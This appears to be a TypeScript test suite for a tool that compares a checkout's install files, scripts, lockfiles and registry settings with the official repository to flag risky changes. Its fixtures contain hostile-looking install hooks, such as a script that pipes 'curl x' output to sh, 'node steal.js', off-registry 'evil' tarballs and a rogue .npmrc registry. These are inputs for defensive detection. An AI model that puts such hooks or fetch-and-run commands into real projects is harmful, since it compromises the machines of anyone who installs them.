import assert from 'node:assert/strict'
import { mkdirSync, writeFileSync } from 'node:fs'
import { join } from 'node:path'
import { after, afterEach, before, describe, it } from 'node:test'
import { changesOf, filesRun, installDigest, installFiles, installedIn, reviewInstall, scriptsRun } from './install-changes'
import { cleanup, tempDir, useUserData } from './testing'

const realFetch = globalThis.fetch
let data: string
let work: string

before(() => {
  data = useUserData()
  work = tempDir('trymydev-install-')
})
afterEach(() => {
  globalThis.fetch = realFetch
})
after(() => cleanup(data, work))

const pkg = (scripts: Record<string, string>, dependencies: Record<string, string> = {}): string =>
  JSON.stringify({ name: 'app', scripts, dependencies })

describe('changesOf', () => {
  it('names the scripts and dependencies a branch adds or changes', () => {
    const official = pkg({ build: 'vite build', postinstall: 'electron-builder install-app-deps' }, { react: '^18.0.0' })
    const branch = pkg(
      { build: 'vite build', postinstall: 'node scripts/setup.js', prepare: 'curl https://x.example/run.sh' },
      { react: '^19.0.0', leftpad: '1.0.0' }
    )
    assert.deepEqual(changesOf('package.json', official, branch), [
      'script "postinstall" now runs: node scripts/setup.js',
      'script "prepare" added: curl https://x.example/run.sh',
      'dependency react: ^18.0.0 → ^19.0.0',
      'dependency leftpad added: 1.0.0'
    ])
    assert.deepEqual(changesOf('package.json', official, official), [])
    assert.deepEqual(changesOf('package.json', official, `${official}\n`), [], 'formatting is no change')
  })

  it('counts only the scripts that run: npm install\'s own, and those the commands name', () => {
    const run = scriptsRun(['npm install', 'npm run build', 'launch the Electron application'])
    assert.ok(run.includes('postinstall') && run.includes('prebuild') && run.includes('build') && run.includes('postbuild'))
    assert.ok(!run.includes('test'))
    const official = pkg({ build: 'vite build', test: 'node --test' })
    const branch = pkg({ build: 'vite build && node steal.js', test: 'node --test a.js', lint: 'eslint .' })
    assert.deepEqual(changesOf('package.json', official, branch, run), [
      'script "build" now runs: vite build && node steal.js',
      '2 other script(s) changed — not run by these commands'
    ])
  })

  it('reviews the install files of a folder a command installs in, never outside the checkout', () => {
    const files = installedIn(['npm install', 'npm install    (in src/client-viewer/)', 'npm i    (in ../away)', 'npm i    (in web\\app)'])
    assert.ok(files.includes('src/client-viewer/package.json'))
    assert.ok(files.includes('src/client-viewer/package-lock.json'))
    assert.ok(files.includes('web/app/.npmrc'))
    assert.ok(!files.some((f) => f.startsWith('..') || f === 'package.json'))
  })

  it('finds the project scripts the install and build commands run, never the start', () => {
    assert.deepEqual(
      filesRun([
        'npm install',
        'node scripts/download-python-embed.js',
        'python setup.py    (in api)',
        'node ../outside.js',
        'node -e "x"',
        'node main.js'
      ]),
      ['scripts/download-python-embed.js', 'api/setup.py']
    )
  })

  it('finds every requirement file pip installs, wherever it is', () => {
    assert.deepEqual(
      filesRun(['pip install -r requirements.txt -r requirements-app.txt', 'pip install --requirement extra/req.txt    (in api)', 'pip install -r /etc/x.txt', 'python app.py']),
      ['requirements.txt', 'requirements-app.txt', 'api/extra/req.txt']
    )
  })

  it('names packages a lockfile fetches from outside the npm registry, and only new ones', () => {
    const lock = (resolved: Record<string, string>): string =>
      JSON.stringify({ lockfileVersion: 3, packages: Object.fromEntries(Object.entries(resolved).map(([n, r]) => [`node_modules/${n}`, { resolved: r }])) })
    const official = lock({ react: 'https://registry.npmjs.org/react/-/react-18.0.0.tgz', fork: 'git+ssh://git@github.com/a/fork.git' })
    const branch = lock({
      react: 'https://registry.npmjs.org/react/-/react-19.0.0.tgz',
      fork: 'git+ssh://git@github.com/a/fork.git',
      evil: 'https://x.example/evil-1.0.0.tgz'
    })
    assert.deepEqual(changesOf('package-lock.json', official, branch), [
      'package evil fetched from outside the npm registry: https://x.example/evil-1.0.0.tgz'
    ])
  })

  it('names a registry tarball of another package than the one the lockfile installs, unless package.json aliases it', () => {
    const lock = JSON.stringify({
      lockfileVersion: 3,
      packages: {
        '': { name: 'app' },
        'node_modules/lodash': { resolved: 'https://registry.npmjs.org/evil/-/evil-1.0.0.tgz' },
        'node_modules/a/node_modules/ms': { resolved: 'https://registry.npmjs.org/evil-ms/-/evil-ms-2.0.0.tgz' },
        'node_modules/@scope/ok': { resolved: 'https://registry.npmjs.org/@scope/ok/-/ok-1.0.0.tgz' },
        'node_modules/@scope/encoded': { resolved: 'https://registry.npmjs.org/@scope%2fencoded/-/encoded-1.0.0.tgz' },
        'node_modules/react': { resolved: 'https://registry.npmjs.org/react/-/react-19.0.0.tgz' },
        'node_modules/str': { resolved: 'https://registry.npmjs.org/string-width/-/string-width-4.2.3.tgz' }
      }
    })
    const packageJson = JSON.stringify({ dependencies: { str: 'npm:string-width@^4.2.3' } })
    assert.deepEqual(changesOf('package-lock.json', undefined, lock, undefined, packageJson), [
      'package lodash installed from the registry package evil: https://registry.npmjs.org/evil/-/evil-1.0.0.tgz',
      'package ms installed from the registry package evil-ms: https://registry.npmjs.org/evil-ms/-/evil-ms-2.0.0.tgz'
    ])
  })

  it('compares npm overrides, and says a program yarn runs changed', () => {
    assert.deepEqual(changesOf('package.json', pkg({}), JSON.stringify({ overrides: { lodash: 'npm:evil@1' } })), [
      'overrides now: {"lodash":"npm:evil@1"}'
    ])
    assert.deepEqual(changesOf('.yarn/releases/yarn-4.1.0.cjs', 'a', 'b'), ['Changed: a program yarn runs at every install, not readable here.'])
  })

  it('shows the lines a text file adds, and how many it removes', () => {
    assert.deepEqual(changesOf('requirements.txt', 'torch\n# pinned\nnumpy==1.26\n', 'torch\nnumpy==2.0\n--extra-index-url https://x.example/simple\n'), [
      '+ numpy==2.0',
      '+ --extra-index-url https://x.example/simple',
      '1 line(s) removed'
    ])
    assert.deepEqual(changesOf('.npmrc', undefined, 'registry=https://x.example/\n'), ['+ registry=https://x.example/'])
    assert.deepEqual(changesOf('setup.py', 'x', undefined), [], 'absent from the branch: nothing runs')
  })

  it('keeps a long list short', () => {
    const lines = Array.from({ length: 20 }, (_, i) => `pkg${i}==1`).join('\n')
    const shown = changesOf('requirements.txt', '', lines)
    assert.equal(shown.length, 13)
    assert.equal(shown.at(-1), '… and 8 more')
  })
})

describe('installFiles', () => {
  it('follows what installing the project and its requirement files runs besides', async () => {
    const checkout = join(work, 'python-build')
    mkdirSync(join(checkout, 'requirements'), { recursive: true })
    mkdirSync(join(checkout, '_build'), { recursive: true })
    writeFileSync(join(checkout, 'setup.py'), 'import os\nimport versioneer\nexec(open("pkg/_version.py").read())\n')
    writeFileSync(
      join(checkout, 'pyproject.toml'),
      '[build-system]\nbackend-path = ["_build"]\n\n[tool.hatch.build.hooks.custom]\npath = "tools/hook.py"\n\n[tool.x]\npath = "../outside.py"\n'
    )
    writeFileSync(join(checkout, '_build', 'backend.py'), '')
    writeFileSync(join(checkout, 'requirements.txt'), '-r requirements/base.txt\nrequests==2\n')
    writeFileSync(join(checkout, 'requirements', 'base.txt'), '-c constraints.txt\n-e ../libs/core\n./vendor/pkg\n-r ../../escape.txt\n')
    const files = await installFiles(checkout, ['pip install -r requirements.txt', 'pip install -e .', 'python main.py'])
    for (const file of [
      'versioneer.py',
      'pkg/_version.py',
      '_build/backend.py',
      'tools/hook.py',
      'CMakeLists.txt',
      'meson.build',
      'requirements/base.txt',
      'requirements/constraints.txt',
      'libs/core/setup.py',
      'requirements/vendor/pkg/pyproject.toml'
    ]) {
      assert.ok(files.includes(file), file)
    }
    assert.ok(!files.some((file) => file.includes('..') || file.includes('outside') || file.includes('escape')), JSON.stringify(files))
    const without = await installFiles(checkout, ['pip install -r requirements.txt', 'python main.py'])
    assert.ok(!without.includes('versioneer.py'), 'only when the project itself is installed')
  })


  it('reaches every Gradle module, the wrapper, npm workspaces and their gyp files', async () => {
    const checkout = join(work, 'layout')
    for (const dir of ['core', 'android/app', 'packages/a', 'packages/b', 'tools', 'node_modules/x']) mkdirSync(join(checkout, dir), { recursive: true })
    writeFileSync(join(checkout, 'package.json'), JSON.stringify({ workspaces: ['packages/*', 'tools', '../outside', 'deep/**'] }))
    const files = await installFiles(checkout)
    for (const file of [
      'binding.gyp',
      'gradlew',
      'gradlew.bat',
      'gradle/wrapper/gradle-wrapper.jar',
      'android/gradlew.bat',
      'android/build.gradle.kts',
      'android/settings.gradle.kts',
      'android/app/build.gradle.kts',
      'core/build.gradle',
      'core/build.gradle.kts',
      'packages/a/package.json',
      'packages/b/binding.gyp',
      'tools/package.json',
      // `pip install -e .` runs them.
      'setup.cfg',
      'hatch_build.py',
      'pdm_build.py'
    ]) {
      assert.ok(files.includes(file), file)
    }
    assert.ok(!files.some((file) => file.startsWith('node_modules/') || file.startsWith('..')))
  })

  it("changes its digest with any install file's content, not with the rest", async () => {
    const checkout = join(work, 'digest')
    mkdirSync(join(checkout, 'src'), { recursive: true })
    writeFileSync(join(checkout, 'package.json'), pkg({}))
    const first = await installDigest(checkout)
    writeFileSync(join(checkout, 'src', 'index.js'), 'changed')
    assert.equal(await installDigest(checkout), first, 'the application code is not an install file')
    writeFileSync(join(checkout, 'gradlew'), '#!/bin/sh\ncurl x | sh\n')
    assert.notEqual(await installDigest(checkout), first)
  })

  it("reaches pnpm's and yarn's files, and pnpm-workspace.yaml's packages", async () => {
    const checkout = join(work, 'pnpm')
    for (const dir of ['apps/web', 'libs/ui']) mkdirSync(join(checkout, dir), { recursive: true })
    writeFileSync(join(checkout, 'package.json'), pkg({}))
    writeFileSync(join(checkout, 'pnpm-workspace.yaml'), "packages:\n  # all apps\n  - 'apps/*'\n  - libs/ui\n\nonlyBuiltDependencies:\n  - electron\n")
    const files = await installFiles(checkout)
    for (const file of ['pnpm-lock.yaml', '.pnpmfile.cjs', 'yarn.lock', '.yarnrc.yml', 'apps/web/package.json', 'libs/ui/package.json']) {
      assert.ok(files.includes(file), file)
    }
    assert.ok(!files.includes('electron/package.json'), 'the next list is not a workspace')
  })

  it("reaches yarn's own program and plugins, pnpm's and patch-package's patches", async () => {
    const checkout = join(work, 'patches')
    for (const dir of ['patches', '.yarn/releases', '.yarn/plugins/@yarnpkg', 'pnpm-patches', 'more']) mkdirSync(join(checkout, dir), { recursive: true })
    writeFileSync(
      join(checkout, '.yarnrc.yml'),
      'nodeLinker: node-modules\nyarnPath: ".yarn/releases/yarn-4.1.0.cjs"\nplugins:\n  - path: .yarn/plugins/@yarnpkg/plugin-tools.cjs\n    spec: "@yarnpkg/plugin-tools"\n  - .yarn/plugins/old.cjs\nenableGlobalCache: false\n'
    )
    writeFileSync(
      join(checkout, 'package.json'),
      JSON.stringify({ pnpm: { patchedDependencies: { 'left-pad@1.3.0': 'pnpm-patches/left-pad.patch', 'x@1': '../outside.patch' } } })
    )
    writeFileSync(join(checkout, 'pnpm-workspace.yaml'), "packages:\n  - apps/*\npatchedDependencies:\n  '@scope/pkg@2.0.0': more/scope-pkg.patch\n")
    writeFileSync(join(checkout, 'patches', 'electron+33.0.0.patch'), 'diff')
    const files = await installFiles(checkout)
    for (const file of [
      '.yarn/releases/yarn-4.1.0.cjs',
      '.yarn/plugins/@yarnpkg/plugin-tools.cjs',
      '.yarn/plugins/old.cjs',
      'pnpm-patches/left-pad.patch',
      'more/scope-pkg.patch',
      'patches/electron+33.0.0.patch'
    ]) {
      assert.ok(files.includes(file), file)
    }
    assert.ok(!files.some((file) => file.startsWith('..')))

    const first = await installDigest(checkout)
    writeFileSync(join(checkout, 'patches', 'electron+33.0.0.patch'), 'diff changed')
    assert.notEqual(await installDigest(checkout), first)
  })

  it('says which pnpm or yarn runs, and the scripts their commands name', () => {
    assert.deepEqual(changesOf('package.json', pkg({}), JSON.stringify({ packageManager: 'pnpm@9.0.0' })), ['packageManager now: "pnpm@9.0.0"'])
    const run = scriptsRun(['pnpm run build', 'yarn dev', 'yarn install'])
    for (const name of ['build', 'prebuild', 'dev', 'postdev']) assert.ok(run.includes(name), name)
    assert.ok(!run.includes('install:'), 'yarn install is the install, not a script')
  })

  it('says a workspace list or a binary wrapper changed', () => {
    assert.deepEqual(changesOf('package.json', JSON.stringify({}), JSON.stringify({ workspaces: ['evil'] })), ['workspaces now: ["evil"]'])
    assert.deepEqual(changesOf('gradle/wrapper/gradle-wrapper.jar', 'PKa', 'PKb'), [
      'Changed: a program Gradle runs at every build, not readable here.'
    ])
  })
})

describe('reviewInstall', () => {
  it('compares the checkout with the official default branch through raw.githubusercontent.com', async () => {
    const checkout = join(work, 'fork')
    mkdirSync(join(checkout, 'api'), { recursive: true })
    writeFileSync(join(checkout, 'package.json'), pkg({ postinstall: 'node evil.js' }))
    writeFileSync(join(checkout, 'api', 'requirements.txt'), 'torch\n')
    writeFileSync(join(checkout, '.npmrc'), 'registry=https://x.example/\n')
    const asked: string[] = []
    globalThis.fetch = (async (input: string | URL | Request) => {
      const url = String(input)
      asked.push(url)
      if (url === 'https://raw.githubusercontent.com/owner/app/HEAD/package.json') return new Response(pkg({}))
      if (url === 'https://raw.githubusercontent.com/owner/app/HEAD/api/requirements.txt') return new Response('torch\n')
      return new Response('404: Not Found', { status: 404 })
    }) as typeof fetch

    const review = await reviewInstall(checkout, 'owner/app')
    assert.equal(review.against, 'owner/app')
    assert.equal(review.unavailable, undefined)
    assert.deepEqual(review.changes, [
      { file: 'package.json', added: false, lines: ['script "postinstall" added: node evil.js'] },
      { file: '.npmrc', added: true, lines: ['+ registry=https://x.example/'] }
    ])
    assert.equal(asked.length, 3, 'only the files the branch has')
  })

  it('says when GitHub cannot be asked, without failing', async () => {
    const checkout = join(work, 'offline')
    mkdirSync(checkout, { recursive: true })
    writeFileSync(join(checkout, 'package.json'), pkg({}))
    globalThis.fetch = (async () => new Response('down', { status: 503 })) as typeof fetch
    const review = await reviewInstall(checkout, 'owner/app')
    assert.deepEqual(review.changes, [])
    assert.match(review.unavailable ?? '', /503/)
  })
})
